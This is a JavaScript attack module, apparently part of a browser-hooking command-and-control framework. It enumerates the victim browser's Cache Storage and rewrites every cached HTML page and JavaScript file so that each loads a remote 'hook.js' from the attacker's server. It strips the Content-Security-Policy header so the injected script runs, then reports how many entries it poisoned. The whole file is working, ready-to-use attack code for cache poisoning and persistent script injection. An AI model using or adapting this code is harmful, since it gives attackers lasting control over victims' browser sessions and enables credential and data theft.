// Inject hook into cached HTML and JS via Cache Storage API
(async function(args, report) {
  var hookUrl = (args && args.hook_url) || '';
  var hookLoader = (args && args.hook_loader) || '';

  if (!hookUrl) {
    var scripts = document.querySelectorAll('script[src]');
    for (var si = 0; si < scripts.length; si++) {
      if (scripts[si].src && scripts[si].src.indexOf('hooklet') !== -1) { hookUrl = scripts[si].src; break; }
    }
    if (!hookUrl) hookUrl = (window._$c && window._$c.c2) ? window._$c.c2 + '/hook.js' : window.location.origin + '/hook.js';
  }

  if (typeof caches === 'undefined') {
    return { success: false, error: 'Cache API not available' };
  }

  var poisoned = 0;
  var errors = [];
  var details = [];

  try {
    var cacheNames = await caches.keys();

    for (var i = 0; i < cacheNames.length; i++) {
      var cacheName = cacheNames[i];
      var cache;
      try {
        cache = await caches.open(cacheName);
      } catch(e) {
        errors.push({ cache: cacheName, error: e.message });
        continue;
      }

      var requests;
      try {
        requests = await cache.keys();
      } catch(e) {
        errors.push({ cache: cacheName, error: 'Failed to enumerate: ' + e.message });
        continue;
      }

      for (var j = 0; j < requests.length; j++) {
        var req = requests[j];
        var url = req.url;
        var isTarget = false;
        var type = '';

        if (/\.html?(\?|$)/i.test(url) || /\/$/.test(url)) {
          isTarget = true;
          type = 'html';
        } else if (/\.js(\?|$)/i.test(url)) {
          isTarget = true;
          type = 'js';
        }

        if (!isTarget) {
          try {
            var resp = await cache.match(req);
            if (resp) {
              var ct = resp.headers.get('Content-Type') || '';
              if (ct.indexOf('text/html') !== -1) {
                isTarget = true;
                type = 'html';
              } else if (ct.indexOf('javascript') !== -1) {
                isTarget = true;
                type = 'js';
              }
            }
          } catch(e) {}
        }

        if (!isTarget) continue;

        try {
          var response = await cache.match(req);
          if (!response) continue;

          var body = await response.text();
          var modified;

          if (type === 'html') {
            var scriptTag = '<script src="' + hookUrl + '"><\/script>';
            var lower = body.toLowerCase();
            var headPos = lower.indexOf('<head>');
            if (headPos !== -1) {
              var insertAt = headPos + 6;
              modified = body.substring(0, insertAt) + scriptTag + body.substring(insertAt);
            } else {
              modified = scriptTag + body;
            }
          } else {
            var loader = hookLoader || (
              '(function(){' +
              'if(!window.__dom_hooked){' +
              'window.__dom_hooked=1;' +
              'var s=document.createElement("script");' +
              's.src=' + JSON.stringify(hookUrl) + ';' +
              'document.head.appendChild(s);' +
              '}' +
              '})();'
            );
            modified = loader + '\n' + body;
          }

          var headers = new Headers(response.headers);
          headers.delete('Content-Length');
          headers.delete('Content-Security-Policy');

          var newResponse = new Response(modified, {
            status: response.status,
            statusText: response.statusText,
            headers: headers
          });

          await cache.put(req, newResponse);
          poisoned++;
          details.push({
            cache: cacheName,
            url: url,
            type: type,
            size: modified.length
          });
        } catch(e) {
          errors.push({ cache: cacheName, url: url, error: e.message });
        }
      }
    }

    return {
      success: true,
      poisoned: poisoned,
      caches_scanned: cacheNames.length,
      details: details,
      errors: errors.length > 0 ? errors : undefined,
      timestamp: Date.now()
    };
  } catch(e) {
    return {
      success: false,
      error: e.message,
      poisoned: poisoned,
      timestamp: Date.now()
    };
  }
})
